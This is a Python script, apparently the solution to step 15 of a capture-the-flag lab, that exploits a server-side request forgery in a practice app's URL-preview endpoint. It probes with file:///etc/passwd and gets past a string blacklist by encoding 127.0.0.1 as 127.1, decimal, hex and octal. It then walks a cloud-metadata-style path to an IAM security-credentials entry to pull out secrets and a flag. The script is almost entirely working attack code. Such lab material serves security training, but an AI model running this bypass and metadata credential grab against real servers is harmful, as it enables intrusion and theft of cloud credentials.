"""15 SSRF: make the server fetch an internal service, bypassing a string blacklist.
The 'internal' service on port 5002 is out of bounds for us; only the server may call it."""
import requests
from common import BASE, ATTACKER, step, show, find_flag, done

URL = f"{BASE}/ssrf/preview"


def fetch(u):
    r = requests.get(URL, params={"url": u})
    return r.status_code, r.text


step("Confirm the server makes outbound requests: an unresolvable host gives a network error")
show("http://ssrf-probe.invalid/", fetch("http://ssrf-probe.invalid/"))
step("Non-http schemes are refused, so file:// and gopher:// are out")
show("file:///etc/passwd", fetch("file:///etc/passwd"))

step("Direct internal URLs are blocked by a blacklist")
for u in ["http://127.0.0.1:5002/", "http://localhost:5002/"]:
    show(u, fetch(u))

step("Alternative encodings of 127.0.0.1 that the blacklist doesn't list")
working = None
for host in ["127.1", "2130706433", "0x7f000001", "017700000001", "127.0.0.2"]:
    code, body = fetch(f"http://{host}:5002/")
    print(f"    {host:14} -> {code} {body[:70]}")
    if code == 200 and "internal-metadata" in body:
        working = working or host

step(f"Walk the metadata tree via {working}")
for path in ["/latest/meta-data/", "/latest/meta-data/iam/security-credentials/web-role"]:
    code, body = fetch(f"http://{working}:5002{path}")
    show(path, body)
done(find_flag(body))
